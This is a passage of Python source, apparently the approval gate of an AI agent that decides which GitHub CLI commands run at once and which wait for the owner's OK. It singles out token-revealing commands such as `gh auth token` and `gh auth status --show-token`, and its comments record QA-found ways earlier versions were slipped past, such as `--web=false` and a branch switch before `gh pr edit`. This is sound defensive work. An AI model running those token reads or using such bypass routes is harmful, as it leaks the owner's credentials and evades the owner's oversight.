    if path[:1] == ["api"] and apart:  # (`gh api $A`: `-X DELETE` in it, maybe.)
        name = VALUE_READ.search(apart[0])
        return refused_for(GH_UNCHECKED, f"${name[1] or name[2]}" if name else "$(…)")
    if group == "api":
        return gh_api_refusal([str(w) if isinstance(w, Splitting) else w for w in rest])
    if group not in GH_READS and group not in GH_FREE:
        said = GH_SAYS.get((group, None))
        return gated(gh_held(group, said) if said else GH_HELD_UNKNOWN.format(group=group))
    reads = GH_READS.get(group, frozenset())
    if reads is None or len(path) == 1:
        return None  # (A group alone shows its help.)
    command = path[1]
    if group == "auth" and command == "token":
        return GH_KEY_ELSEWHERE
    if group == "auth" and command == "git-credential":
        return GIT_CREDENTIALS  # (gh's git credential helper: `get` prints the token, RC2-2.)
    if (group, command) == ("config", "get") and any(
        GH_TOKEN_SETTING.search(word) for word in option_free(rest, {"-h", "--host"})
    ):
        return GH_SHOWS_KEYS
    if group == "auth" and command == "status" and shows_token(rest):
        return GH_SHOWS_KEYS
    if (group, command) in GH_NESTED_READS:
        if len(path) == 2 or path[2] in GH_NESTED_READS[(group, command)]:
            return None
    elif command in reads:
        return None
    if rest and all(word in GH_HELP for word in rest):
        return None  # (Its help only.)
    if command in GH_FREE.get(group, frozenset()):
        return gh_free_words(group, command, [*leading_options(before), *rest])
    if group == "variable" and command in GH_WRITES[group]:
        given = [*leading_options(before), *rest]
        return gated(gh_held(f"variable {command}", variable_said(given)))
    said = GH_SAYS.get((group, command)) or GH_SAYS.get((group, None))
    shown = " ".join(path[:3] if (group, command) in GH_NESTED_READS else path[:2])
    return gated(gh_held(shown, said) if said else GH_HELD_WRITE.format(command=shown))


# A gh command's card (gh_command): the command, then what it does (GH_SAYS); or the command,
# which gh doesn't know, or that may write as the owner. Its reason is what it does (Worded).
GH_HELD = "`gh {command}`: {said}"
GH_HELD_UNKNOWN = (
    "`gh {group}`, which isn't one of gh's commands Chief of Staff knows (an extension's or an "
    "alias's, maybe)"
)
GH_HELD_WRITE = "`gh {command}`, which may write to GitHub as the owner"


def gh_held(command: str, said: str) -> str:
    """`gh <command>`: what it does (GH_HELD), its reason what it does."""
    return worded(GH_HELD.format(command=command, said=said), said)


def gh_free_words(group: str, command: str, words: list[str]) -> str | None:
    """What gh's ordinary work says by its words (gh's options before its command too): an
    approval (`gh pr review --approve`), a comment as the owner (any other review, `gh pr|issue
    comment`, a close or reopen given one: gh_comments), a close deleting a PR's branch, a
    repository's visibility, default branch or settings, a sync of one on GitHub, a release where
    it may be public. A merge of any PR runs at once (Dec 15), as does `gh pr update-branch`, but
    as Autopilot reads a worker's line that asks first (MERGES_HELD)."""
    if (group, command) == ("pr", "merge") and MERGES_HELD.get():
        return gated(gh_held("pr merge", MERGING_ASKS))
    if (group, command) == ("pr", "review"):
        flags = gh_flags(words, REVIEW_FLAGS)
        if flags.certain and flags.on("--help"):
            return None  # (gh's help: nothing posted.)
        approving = flags.on("--approve") if flags.certain else review_approves(words)
        if reason := words_refusal(flags, ("--body",), approving):
            return reason
        return gated(APPROVING if approving else gh_held("pr review", COMMENTING))
    if group in {"pr", "issue"} and command == "comment" and deletes_last(words):
        return gated(gh_held(f"{group} {command}", COMMENT_DELETED))
    if group in {"pr", "issue"} and gh_comments(group, command, words):
        flags = gh_flags(words, GH_POST_FLAGS[(group, command)])
        if reason := words_refusal(flags, ("--body",) if command == "comment" else ("--comment",)):
            return reason
        return gated(gh_held(f"{group} {command}", COMMENTING))
    if (group, command) == ("pr", "close") and (label := branch_touched(words)) is not None:
        return own_pr_or(label, BRANCH_DELETED)
    if (group, command) == ("pr", "edit"):
        return pr_edit_refusal(words)
    if group == "repo" and command in {"create", "new"}:
        return repo_creation(words)
    if (group, command) == ("repo", "edit"):
        return repo_edit(words)
    if (group, command) == ("repo", "sync"):
        named = option_free(words, {"-b", "--branch", "-s", "--source"})
        if not named:
            return None  # (This machine's repository, from its remote.)
        return None if gh_repo_own(github_name(named[0])) else gated(SYNCED)
    if group == "release":
        return release_refusal(command, words)
    return None


# gh's flags of its commands that post what a worker writes as the owner's words (gh_comments,
# gh_flags), as gh 2.89 has them: by long name, the letter it goes by too ("" for none) and
# whether it takes a value (else it is a switch); `--repo` is `gh pr`'s and `gh issue`'s own.
COMMENT_FLAGS = {
    "--body": ("b", True), "--body-file": ("F", True), "--editor": ("e", False),
    "--web": ("w", False), "--edit-last": ("", False), "--delete-last": ("", False),
    "--yes": ("", False), "--create-if-none": ("", False), "--repo": ("R", True),
    "--help": ("h", False),
}  # fmt: skip
GH_POST_FLAGS: dict[tuple[str, str], dict[str, tuple[str, bool]]] = {
    ("pr", "comment"): COMMENT_FLAGS,
    ("issue", "comment"): COMMENT_FLAGS,
    ("pr", "close"): {"--comment": ("c", True), "--delete-branch": ("d", False),
                      "--repo": ("R", True), "--help": ("h", False)},
    ("issue", "close"): {"--comment": ("c", True), "--reason": ("r", True),
                         "--duplicate-of": ("", True), "--repo": ("R", True),
                         "--help": ("h", False)},
    ("pr", "reopen"): {"--comment": ("c", True), "--repo": ("R", True), "--help": ("h", False)},
    ("issue", "reopen"): {"--comment": ("c", True), "--repo": ("R", True),
                          "--help": ("h", False)},
}  # fmt: skip
REVIEW_FLAGS = {
    "--approve": ("a", False), "--comment": ("c", False), "--request-changes": ("r", False),
    "--body": ("b", True), "--body-file": ("F", True), "--repo": ("R", True),
    "--help": ("h", False),
}  # fmt: skip
# A switch's value as pflag reads it (strconv.ParseBool): anything else, gh refuses to run.
PFLAG_TRUE = frozenset({"1", "t", "T", "TRUE", "true", "True"})
PFLAG_FALSE = frozenset({"0", "f", "F", "FALSE", "false", "False"})


@dataclass
class GhFlags:
    """gh's flags among a command's words as gh reads them (gh_flags): each one's values by its
    long name, in order (a switch's "true" or "false"), and whether the reading is certain: no
    option gh doesn't have, no switch given a word it doesn't take, no value missing, nothing a
    variable or a substitution makes (`$W` may be `--web=false`)."""

    values: dict[str, list[str]]
    certain: bool

    def on(self, name: str) -> bool:
        """Whether a switch is on, as the last time it is given says."""
        given = self.values.get(name)
        return bool(given) and given[-1] == "true"


@functools.lru_cache(maxsize=32)
def switch_run(letters: frozenset[str]) -> re.Pattern[str] | None:
    """A run of these switches' letters, as a regex (gh_flags)."""
    return re.compile("[" + re.escape("".join(sorted(letters))) + "]+") if letters else None


def gh_flags(words: list[str], flags: dict[str, tuple[str, bool]]) -> GhFlags:
    """A gh command's flags among its words, as gh (spf13/pflag) reads them: `--name=value`;
    a switch alone, `--web`, or `=` one of strconv's words for true and false; a value is the
    next word whatever it is (`--body --web` is a body of "--web"); letters in a row, `-ew`, a
    value's letter taking the rest (`-bhi`) or the next word, `-w=false` and `-b=x` too; `--`
    ends them."""
    values: dict[str, list[str]] = {}
    certain = True
    letters = {letter: name for name, (letter, _) in flags.items() if letter}
    switches = switch_run(frozenset(key for key, name in letters.items() if not flags[name][1]))

    def put(name: str, value: str, given: str) -> bool:
        """Its value kept, of its word's kind (`given`: Said, Unpaired, Expanding, words_refusal
        reads them); False where it isn't read for certain: a switch's word it doesn't take,
        one the shell splits into words (`--body $B`: options, maybe). A value made as it runs
        (`--body "$(cat note.md)"`) is one word, read as such."""
        if not flags[name][1]:
            if value not in PFLAG_TRUE and value not in PFLAG_FALSE:
                return False
            value = "true" if value in PFLAG_TRUE else "false"
        elif isinstance(given, (Said, Unpaired, Expanding)):
            value = type(given)(value)
        values.setdefault(name, []).append(value)
        return not isinstance(given, Splitting)

    at = 0
    while at < len(words):
        word = words[at]
        at += 1
        if isinstance(word, Splitting) or (
            RUNTIME_MADE.search(word) and not isinstance(word, Said)
        ):
            certain = False  # (What it is to gh is known only as it runs: an option, maybe.)
            continue
        if word == "--":
            break
        if word.startswith("--"):
            name, given, value = word.partition("=")
            if name not in flags:
                certain = False
                continue
            source = word
            if not given and flags[name][1]:
                if at == len(words):
                    certain = False
                    continue
                value, source, at = words[at], words[at], at + 1
            elif not given:
                value = "true"
            certain = put(name, value, source) and certain
            continue
        if not word.startswith("-") or len(word) == 1:
            continue  # (A word of its own: the PR's or the issue's.)
        index = 1
        while index < len(word):
            # (A run of switches at once, each on, but the last before an `=`, read with it
            # below: letter by letter, the rest of the word copied at each, a long one took
            # seconds, RC6-4.)
            if switches and (run := switches.match(word, index)):
                end = run.end() - (word[run.end() : run.end() + 1] == "=")
                for letter in dict.fromkeys(word[index:end]):
                    put(letters[letter], "true", word)
                index = end
                if index >= len(word):
                    break
            name = letters.get(word[index])
            if name is None:
                certain = False
                break
            if word[index + 1 : index + 2] == "=" and index + 2 < len(word):
                certain = put(name, word[index + 2 :], word) and certain  # (`-w=false`, `-b=x`.)
                break
            if not flags[name][1]:
                put(name, "true", word)
                index += 1
                continue
            if index + 1 < len(word):  # (`-bhi`: its value, the rest of the word.)
                certain = put(name, word[index + 1 :], word) and certain
            elif at < len(words):
                certain = put(name, words[at], words[at]) and certain
                at += 1
            else:
                certain = False
            break
    return GhFlags(values, certain)


def words_refusal(flags: GhFlags, names: Iterable[str], approving: bool = False) -> str | None:
    """Why a gated comment's, review's or approval's words (gh_flags; `names`: the flags that hold
    them, the last one given posted) can't be marked on its card as posted (0.1.73 RC6-1): read
    from a file or an editor (WORDS_UNSAID); one of them made as it runs (word_refusal); not
    given (gh would ask; an approval needs none), or gh's words not read for certain
    (WORDS_UNSAID); the command not standing as its own (GH_STANDING). None when they're
    written out."""
    if flags.on("--editor"):
        return WORDS_UNSAID
    given = [value for name in names for value in flags.values.get(name, [])]
    if files := flags.values.get("--body-file"):
        if given or not flags.certain or body_file(files[-1]) is None:
            return WORDS_UNSAID  # (Both given, gh refuses; one the card can't show: R8.)
        return GH_STANDING.get()() or None
    if reason := next(filter(None, map(word_refusal, given)), None):
        return reason
    if not flags.certain or not (given or approving):
        return WORDS_UNSAID
    return GH_STANDING.get()() or None


def field_value(given: str) -> str:
    """A gh api field's value, of its kind (Said, FileSaid…)."""
    if isinstance(given, FileSaid):
        return file_said("", given.path)
    return type(given)(given.partition("=")[2])


def word_refusal(value: str) -> str | None:
    """Why a comment's words, as gh's flag or gh api's field takes them, aren't what's posted:
    one shells read apart in `$(cat <<'EOF' … EOF)` (WORDS_UNPAIRED); `$`, a backquote, a
    substitution, a pattern or `~` (WORDS_EXPANDED). None for words written out, or Said."""
    if isinstance(value, Said):
        return None
    if isinstance(value, FileSaid):
        return None if body_file(value.path) is not None else WORDS_EXPANDED
    if isinstance(value, Unpaired):
        return WORDS_UNPAIRED
    if isinstance(value, Expanding) or RUNTIME_MADE.search(value) or "`" in value:
        return WORDS_EXPANDED
    return None


def gh_comments(group: str, command: str, words: list[str]) -> bool:
    """Whether `gh pr|issue <command>` with these words posts a comment as the owner (0.1.73 RC5,
    QA's RC5-1: `--web=false` posted, as gh reads it): `comment` but one gh's words say for
    certain only opens the browser to write it, deletes their last one, or shows gh's help; a
    close or a reopen given one, or whose words it can't read for certain."""
    flags = GH_POST_FLAGS.get((group, command))
    if flags is None:
        return False
    read = gh_flags(words, flags)
    if command == "comment":
        unsaid = read.on("--web") or read.on("--delete-last") or read.on("--help")
        return not (read.certain and unsaid)
    return not read.certain or "--comment" in read.values


def deletes_last(words: list[str]) -> bool:
    """Whether `gh pr|issue comment` with these words deletes the account's last comment there
    (`--delete-last`, read for certain; not its help): the owner's, maybe."""
    read = gh_flags(words, GH_POST_FLAGS[("pr", "comment")])
    return read.certain and read.on("--delete-last") and not read.on("--help")


def option_free(words: list[str], valued: Iterable[str]) -> list[str]:
    """The words that are no option nor an option's value (`valued`: those that take the next
    word), past `--` all of them."""
    valued = set(valued)
    found: list[str] = []
    at = 0
    while at < len(words):
        word = words[at]
        at += 1
        if word == "--":
            return found + words[at:]
        if word.startswith("-") and len(word) > 1:
            if word in valued:
                at += 1
            continue
        found.append(word)
    return found


def flag_on(words: list[str], names: Iterable[str]) -> bool | None:
    """Whether a switch among `names` is on (`--draft`, `--draft=true`; the last counts), None
    when none is given."""
    found = None
    for word in words:
        name, given, value = word.partition("=")
        if name in names:
            found = not given or value.lower() not in FALSE_WORDS
    return found


def review_approves(words: list[str]) -> bool:
    """Whether `gh pr review`'s words approve (`--approve`, `-a` among its letters)."""
    return any(
        word.partition("=")[0] == "--approve"
        or (word[:1] == "-" and word[1:2] != "-" and "a" in word[1:].partition("=")[0])
        for word in words
    )


def repo_creation(words: list[str]) -> str | None:
    """`gh repo create`: a private repository runs at once; a public or internal one, or one
    whose visibility it doesn't say, waits for the owner's OK."""
    if flag_on(words, {"--private"}):
        return None
    if flag_on(words, {"--public"}):
        return gated(PUBLIC_REPO)
    if flag_on(words, {"--internal"}):
        return gated(INTERNAL_REPO)
    return gated(UNSAID_REPO)


def repo_edit(words: list[str]) -> str | None:
    """`gh repo edit`: its text, topics and features run at once; its default branch in a
    repository its tasks created (or a new one: repo_is_own); its visibility, and any other
    setting (who may fork it, its security features), wait for the owner's OK."""
    named, other, default, visibility = [], [], False, False
    at = 0
    while at < len(words):
        word = words[at]
        at += 1
        name, given, _ = word.partition("=")
        if not word.startswith("-") or word == "-":
            named.append(word)
            continue
        if name in REPO_EDIT_VALUED and not given:
            at += 1
        if name == "--default-branch":
            default = True
        elif name in {"--visibility", "--accept-visibility-change-consequences"}:
            visibility = visibility or name == "--visibility"
        elif name not in REPO_EDIT_FREE:
            other.append(name)
    effects = [VISIBILITY] if visibility else []
    # (`--`, which ends gh's options, named only where nothing else is: 0.1.79 said so.)
    flags = [flag for flag in dict.fromkeys(other) if flag != "--" or not visibility]
    if flags:
        effects.append(REPO_SETTINGS.format(flags=", ".join(flags)))
    repo = github_name(named[0]) if named else here_repo()
    if default and not gh_repo_own(repo):
        effects.append(unconfirmed(repo, DEFAULT_BRANCH))
    return gated(effects_said(effects)) if effects else None


def effects_said(effects: list[str]) -> str:
    """What a repository's write does, as its card says it: each of its effects, the first as it
    is, the rest of the same repository (`renaming it`, `changing its settings`), joined ("A, B
    and C"). HC26-L1 (page QA, 0.1.79 RC4): a card said only "renaming a repository" of a rename
    that also made it public. Its reason (Worded's base, which CARD_KINDS reads) is the first
    effect only the owner allows, else the first: Autopilot's OK lifts it only where it may allow
    each effect (0.1.80)."""
    said = [effects[0]] + [
        effect.removesuffix(" a repository") + " it"
        if effect.endswith(" a repository")
        else effect.replace(" a repository's ", " its ", 1)
        for effect in effects[1:]
    ]
    bases = [getattr(effect, "base", "") or str(effect) for effect in effects]
    base = next((base for base in bases if card_kind(base) != ""), bases[0])
    return worded(said[0] if len(said) == 1 else f"{', '.join(said[:-1])} and {said[-1]}", base)


def release_refusal(command: str, words: list[str]) -> str | None:
    """`gh release create`, `edit` or `upload`: a draft runs at once, as does any of these in a
    private repository (GitHub's word, or its record: FACTS); in a public one, or one whose
    visibility isn't known, it waits for the owner's OK."""
    if command in {"create", "new", "edit"} and flag_on(words, {"-d", "--draft"}):
        return None  # (A draft: seen only by those who may push there.)
    repo = ""
    for at, word in enumerate(words):
        name, given, value = word.partition("=")
        if name in {"-R", "--repo"}:
            repo = value if given else (words[at + 1] if at + 1 < len(words) else "")
        elif word.startswith("-R") and len(word) > 2:
            repo = word[2:]
    repo = github_name(repo) if repo else here_repo()
    private = gh_repo_private(repo)
    if private:
        return None
    return gated(release_unsaid(repo, private))


def release_unsaid(repo: str, private: bool | None) -> str:
    """Why a release not known private waits: in a public repository, one GitHub didn't say of,
    or one the line doesn't tell (UNTOLD_RELEASE: `repo` "", GitHub never asked)."""
    if private is False:
        return PUBLIC_RELEASE
    return MAYBE_PUBLIC_RELEASE if repo else UNTOLD_RELEASE


def shows_token(words: Iterable[str]) -> bool:
    """Whether `gh auth status` is told to print the tokens (`-t`, `--show-token`, `-at`)."""
    for word in words:
        name, _, value = word.partition("=")
        if name == "--show-token" and value.lower() not in {"false", "0", "f"}:
            return True
        if word[:1] == "-" and word[1:2] != "-":
            for letter in word[1:]:
                if letter == "t":
                    return True
                if letter in "hq":  # (Its value follows: `-hgithub.com`.)
                    break
    return False


def leading_options(words: list[str]) -> list[str]:
    """The options among gh's words before its command ends (`gh pr -R o/r merge`), with their
    values, as gh_path skips them."""
    found: list[str] = []
    at = 0
    while at < len(words):
        word = words[at]
        at += 1
        if word.startswith("-") and len(word) > 1:
            found.append(word)
            if "=" not in word and word not in GH_FLAGS and at < len(words):
                found.append(words[at])
                at += 1
    return found


def pr_label(named: list[str], repo: str) -> str:
    """The PR ("owner/repo#n", lowercase) a gh pr command's words name plainly: its URL alone,
    or its number with --repo; "" for any other (a branch, nothing, more than one)."""
    if len(named) == 1 and (url := PR_URL_NAMED.fullmatch(named[0])):
        return f"{url[1]}/{url[2]}#{int(url[3])}".lower()
    if (
        len(named) == 1
        and (number := PR_NUMBERED.fullmatch(named[0]))
        and (found := REPO_NAMED.fullmatch(repo))
    ):
        return f"{found[1]}/{found[2]}#{int(number[1])}".lower()
    return ""


# A PR's branch deleted (`gh pr close --delete-branch`): of its own PR (OWN_PRS: by record, its
# head its own: head_is_own) at once; of another, a teammate's branch for all the worker knows,
# with the owner's OK (0.1.73 RC2-3; a deletion, Dec 15 as before). A rebase of any PR's branch
# (`gh pr update-branch --rebase`) runs at once (Dec 15).
PR_CLOSE_VALUED = (frozenset({"--comment", "--repo"}), "cR")
BRANCH_DELETED = "closing a PR and deleting its branch ({label})"
VOUCHED = frozenset({"close"})


def pr_words(words: list[str], valued: tuple[frozenset[str], str]) -> tuple[list[str], str, set]:
    """A gh pr command's words as gh reads them (`valued`: its long options and its letters
    that take a value): those that name its PR (no option, nor an option's value), the
    repository it is given (-R, --repo), and its switches (long ones whole, short ones by
    letter; one set false, `--x=false`, not)."""
    named: list[str] = []
    repo, switches, at = "", set(), 0
    while at < len(words):
        word = words[at]
        at += 1
        if word == "--":
            named += words[at:]
            break
        if word.startswith("--"):
            name, equals, value = word.partition("=")
            if name in valued[0]:
                if not equals:
                    value, at = (words[at] if at < len(words) else ""), at + 1
                repo = value if name == "--repo" else repo
            elif not equals or value.lower() not in FALSE_WORDS:
                switches.add(name)
            continue
        if word.startswith("-") and len(word) > 1:
            for index, letter in enumerate(word[1:], 2):
                if letter in valued[1]:
                    value = word[index:].removeprefix("=")
                    if not word[index:]:
                        value, at = (words[at] if at < len(words) else ""), at + 1
                    repo = value if letter == "R" else repo
                    break
                switches.add(letter)
            continue
        named.append(word)
    return named, repo, switches


def branch_touched(words: list[str]) -> str | None:
    """The PR whose branch `gh pr close` deletes by these words (pr_label: "" for one not named
    plainly); None when it deletes none."""
    named, repo, switches = pr_words(words, PR_CLOSE_VALUED)
    return pr_label(named, repo) if switches & {"--delete-branch", "d"} else None


# A PR edited (the owner's real counts, 0.1.77): one its tasks opened (OWN_PRS, UNVERIFIED_PRS:
# by record) or of a repository they created at once, another with the owner's OK, by gh's
# command (pr_edit_refusal), GitHub's API (a PATCH of a PR but its state alone: "pr-edit") and
# MCP server (update_pull_request); GraphQL's updatePullRequest names a PR by its node, which the
# floor can't tell is its own: it waits (GQL_SAYS).
PR_EDIT_VALUED = (
    frozenset({"--title", "--body", "--body-file", "--base", "--add-label", "--remove-label",
               "--add-reviewer", "--remove-reviewer", "--add-assignee", "--remove-assignee",
               "--add-project", "--remove-project", "--milestone", "--repo"}),
    "tbFBmR",
)  # fmt: skip
PR_EDITED = "editing a PR its tasks didn't open ({label})"
PR_STATE_FIELDS = frozenset({"state"})
MCP_PR_STATE = frozenset({"owner", "repo", "pullNumber", "state", "draft", "reviewers"})


def pr_edit_refusal(words: list[str]) -> str | None:
    """`gh pr edit`'s PR by these words: named plainly (pr_label), by its number alone in the
    line's folder's repository (here_repo), or not named, the PR of the folder's branch (its own
    when the branch is: OWN_BRANCHES, current_branches; or in a repository its tasks created), or
    named by that branch; pr_edited."""
    named, repo, _ = pr_words(words, PR_EDIT_VALUED)
    label = pr_label(named, repo)
    if not label and not repo and len(named) == 1 and (number := PR_NUMBERED.fullmatch(named[0])):
        label = f"{here}#{int(number[1])}".lower() if (here := here_repo()) else ""
    if not label and not repo and not HOST_ELSEWHERE.get():
        folder = GH_HERE.get()
        if (
            not named
            and folder
            and not gh_line_repointed()  # (GIT_DIR, a .git swapped: another's branch too.)
            and (heads_own(folder) or here_repo() in OWN_REPOS.get())
        ):
            return None  # (The PR of its own branch, or of a repository its tasks created.)
        if len(named) == 1 and named[0] in OWN_BRANCHES.get():
            return None
    return pr_edited(label)


# 0.1.79 (QA's G-2 on 0.1.77 RC3): gh's command that names no PR works on the PR of the branch its
# folder's checkout is on as it runs: the one the line leaves it on before it (gh_heads), not the
# one it was on before the line (`git checkout feature && gh pr edit --title x`, from the worker's
# own branch, edited feature's PR at once). What gh_heads says of a branch: the folder's own, as
# it was (HEAD_HERE); the PR the line's own `gh pr create` opened since (HEAD_MADE); the PR `gh
# pr checkout` names, by its words after "#" (PR_CHECKOUT_VALUED); and command_head, the branch
# before the line's last switch (HEAD_BACK: `git checkout -`).
HEAD_HERE, HEAD_MADE, HEAD_BACK = "\x00", "\x01", "\x02"
PR_CHECKOUT_VALUED = (frozenset({"--branch", "--repo"}), "bR")
GH_HEADS_SAID = re.compile(r"\b(?:checkout|switch|branch|symbolic-ref)\b")


def heads_own(folder: str) -> bool:
    """Whether the PR of the branch a gh that names none finds its folder on is the worker's
    own: the folder's branch (current_branches) one of OWN_BRANCHES, or each the line may leave
    it on (gh_heads) its own."""
    line = GH_LINE.get()
    heads = gh_heads(line[0], folder) if line is not None else None
    if heads is None:
        return bool(current_branches(folder) & OWN_BRANCHES.get())
    for head in heads:
        if head == HEAD_HERE:
            mine = bool(current_branches(folder) & OWN_BRANCHES.get())
        elif head.startswith("#"):
            mine = checked_out_own(head[1:].split("\x1f") if head[1:] else [])
        else:
            mine = head == HEAD_MADE or head in OWN_BRANCHES.get()
        if not mine:
            return False
    return True


def checked_out_own(words: list[str]) -> bool:
    """Whether the PR `gh pr checkout` names by these words is the worker's own (pr_edited):
    named plainly, or by its number alone in the line's folder's repository."""
    named, repo, _ = pr_words(words, PR_CHECKOUT_VALUED)
    label = pr_label(named, repo)
    if not label and not repo and len(named) == 1 and (number := PR_NUMBERED.fullmatch(named[0])):
        label = f"{here}#{int(number[1])}".lower() if (here := here_repo()) else ""
    return bool(label) and pr_edited(label) is None


@functools.lru_cache(maxsize=16)
def gh_heads(command: str, folder: str) -> frozenset[str] | None:
    """The branches a line's gh may find its folder's checkout on (HEAD_HERE, HEAD_MADE, "#…":
    as said above): None where the line switches none before its last gh (in all of it where it
    may run a gh later: gh_later). A switch (`git checkout`, `switch`, `branch -m`,
    `symbolic-ref`; `gh pr checkout`) or a PR opened plainly (`gh pr create`, no other head
    named) leaves it there where it is a command of its own, joined to the gh by `&&` alone;
    where it may not have run first, there or where it was. A checkout of a name that is a file
    or a folder there restores it (git switches to no branch then); `git checkout -` goes back
    to where the line's switch before it left; a switch to one that can't be read (`-` before
    any, a variable's, git given another folder) is to "": not known."""
    if not GH_HEADS_SAID.search(command) and not GH_HEADS_SAID.search(squashed(command)):
        return None
    parts = line_parts(command)
    if parts is None:
        return frozenset({""})
    ghs = [at for at, (text, _) in enumerate(parts)
           if GH_WORD.search(text) or GH_WORD.search(squashed(text))]  # fmt: skip
    if not ghs:
        return None
    later = gh_later(command)
    end = len(parts) if later else ghs[-1] + 1
    heads: set[str] | None = None
    back: set[str] = {""}  # (Where `git checkout -` goes: before the line, not known.)
    for at, (text, _) in enumerate(parts[:end]):
        try:
            commands = line_commands(text)
        except TooComplexError:
            return frozenset({""})
        alone = len(commands) == 1 and not later
        alone = alone and all(joiner == "&&" for _, joiner in parts[at : end - 1])
        for _, rest in commands:
            head, sure = command_head(rest, folder)
            if head is None:
                continue
            was, going = heads or {HEAD_HERE}, back if head == HEAD_BACK else {head}
            heads, back = set(going) if alone and sure else was | going, was
    return None if heads is None else frozenset(heads)


def gh_given(words: Sequence[str], name: str, letter: str) -> bool:
    """Whether gh's words give an option, by its name (`--head x`, `--head=x`) or its letter,
    alone or among others (`-H x`, `-Hx`, `-dH x`; a value of another's that holds it too)."""
    return any(
        word == f"--{name}"
        or word.startswith(f"--{name}=")
        or (word[:1] == "-" and word[1:2] not in {"-", ""} and letter in word[1:])
        for word in words
    )


def command_head(rest: Sequence[str], folder: str) -> tuple[str | None, bool]:
    """Where a command (its words past what it sets) leaves its folder's checkout, as gh_heads
    reads it: None where it switches none; and whether it is there for sure where the command
    ran (`git checkout <name>` of no file there, `switch`, a branch made and switched to,
    gh's `pr checkout` and `pr create` of the branch, in its repository), not where it may be
    (`git checkout -t`, `branch -m` of a branch it names, `symbolic-ref`)."""
    program = program_of(rest[0]) if rest else ""
    if program == "gh":
        path, after = gh_path(list(rest[1:]))
        given = [*leading_options(list(rest[1 : len(rest) - len(after)])), *after]
        if path == ["pr", "checkout"]:
            return "#" + "\x1f".join(given), True
        if path != ["pr", "create"] or gh_given(given, "head", "H") or gh_given(given, "repo", "R"):
            return None, False  # (A PR opened for another branch, or another repository's.)
        return HEAD_MADE, True
    if program != "git":
        return None, False
    command, given, own = git_command_given(rest)
    if command in {"checkout", "switch"} and [w for w in own if w not in SWITCH_FLAGS] in (
        ["-"],
        ["@{-1}"],
    ):
        return (HEAD_BACK, True) if not {"-C", "--git-dir"} & set(given) else ("", False)
    if command in {"checkout", "switch"}:
        what = switch_of([command, *own])
    elif command == "branch":
        what = renamed_or_made([command, *own])
    elif command == "symbolic-ref":
        what = pointed([command, *own])
    else:
        return None, False
    if what is None or what[0] == "made":
        return None, False
    kind, name = what
    if kind == "branch?" and lexists(folder, name):
        return None, False  # (A file or a folder of that name: git restores it.)
    if kind == "unknown" or not BRANCH_NAME.fullmatch(name) or {"-C", "--git-dir"} & set(given):
        return "", False
    return name, kind in {"new", "switched", "branch?"}


def pr_edited(label: str) -> str | None:
    """None for an edit of a PR its tasks opened ("owner/repo#n": OWN_PRS, UNVERIFIED_PRS) or of
    a repository they created (OWN_REPOS), not on another host; else a card (PR_EDITED)."""
    mine = OWN_PRS.get() | UNVERIFIED_PRS.get()
    if (
        label
        and not HOST_ELSEWHERE.get()
        and (label in mine or label.partition("#")[0] in OWN_REPOS.get())
    ):
        return None
    return gated(
        unconfirmed(label, PR_EDITED.format(label=label or "a PR it doesn't name plainly"))
    )


def own_pr_or(label: str, reason: str) -> str | None:
    """None for a PR of the worker's own (OWN_PRS, not on another host), else `reason`, for
    the owner's OK."""
    if label and label in OWN_PRS.get() and not HOST_ELSEWHERE.get():
        return None
    return gated(reason.format(label=label or "a PR it doesn't name plainly"))


def plain_merges(command: str, depth: int = 0) -> list[list[str]] | None:
    """The words of each `gh pr merge` a line runs as a command of its own, or in a
    substitution (what follows `pr merge`, gh's options before it too); None when the line
    doesn't parse, nests deeper than MOST_NESTED, or one runs with words read from its input
    (xargs)."""
    found = plain_pr(command, frozenset({"merge"}), depth)
    return None if found is None else [words for _, words in found]


def plain_pr(
    command: str, wanted: frozenset[str], depth: int = 0
) -> list[tuple[str, list[str]]] | None:
    """Each `gh pr <command>` of `wanted` a line runs (plain_gh)."""
    return plain_gh(command, "pr", wanted, depth)


def plain_gh(
    command: str, group: str, wanted: frozenset[str], depth: int = 0
) -> list[tuple[str, list[str]]] | None:
    """Each `gh <group> <command>` of `wanted` a line runs as a command of its own, or in a
    substitution: its command and its words (what follows it, gh's options before it too);
    None when the line doesn't parse, nests deeper than MOST_NESTED, or one runs with words
    read from its input (xargs)."""
    if depth > MOST_NESTED:
        return None
    try:
        parsed = shell_commands(command)
    except TooComplexError:
        return None
    if parsed is None:
        return None
    commands, inside = parsed
    found: list[tuple[str, list[str]]] = []
    movers = bool(GH_MOVERS.search(squashed(command)))
    for _, words in commands:
        rest, xargs = unwrapped(words)
        if not rest or program_of(rest[0]) != "gh":
            continue
        if movers and folder_given(words[: len(words) - len(rest)]):
            return None  # (`env -C ../owner gh pr close 3`: another folder's, QA's G-1.)
        path, after = gh_path(rest[1:])
        if path[:1] == [group] and path[1:2] and path[1] in wanted:
            if xargs:
                return None
            found.append((path[1], [*leading_options(rest[1 : len(rest) - len(after)]), *after]))
    for body in inside:
        if (more := plain_gh(body, group, wanted, depth + 1)) is None:
            return None
        found += more
    return found


def approves(said: str) -> bool:
    """Whether a line's words approve a PR: `gh pr review` with --approve (or -a among its
    letters), or GitHub's API for a review that says APPROVE; each part of the line read once."""
    if API_APPROVE.search(said) and API_REVIEWS.search(said) and gh_api_writes(said):
        return True
    for part in LINE_PARTS.split(said) if GH_REVIEW.search(said) else ():
        if (found := GH_REVIEW.search(part)) and any(
            word.partition("=")[0] == "--approve" or (word[:2] != "--" and "a" in word[1:])
            for word in part[found.end() :].split()
            if word.startswith("-")
        ):
            return True
    return False


def merge_labels(command: str) -> list[str]:
    """The PRs ("owner/repo#n") a line's merges name plainly, in order (its URL, or its number
    with --repo: pr_label), for the Ready to merge card of a worker that asks first
    (Events.merge_card); none of one that only shows gh's help."""
    labels = []
    for words in plain_merges(command) or []:
        named, repo, switches = pr_words(words, MERGE_PR_VALUED)
        labels.append("" if switches & {"--help", "h"} else pr_label(named, repo))
    return list(dict.fromkeys(label for label in labels if label))


def vouched_labels(command: str) -> list[str]:
    """The PRs ("owner/repo#n") a line closes deleting their branch, named plainly, in order:
    those it closes so at once only when their head is the worker's own work
    (Events.unverified_heads asks GitHub of them)."""
    labels = [branch_touched(words) or "" for _, words in plain_pr(command, VOUCHED) or []]
    return list(dict.fromkeys(label for label in labels if label))


# gh's host for a repository it is given by name: github.com, unless GH_HOST says another (RC1-5).
GH_HOST_NAMED = re.compile(r"\bGH_HOST\b")
GH_HOST_READ = re.compile(r"\$\{?GH_HOST\b[^}\s]*\}?")


def other_host(command: str, depth: int = 0) -> bool:
    """Whether a line may send gh to another host than github.com: GH_HOST given another value
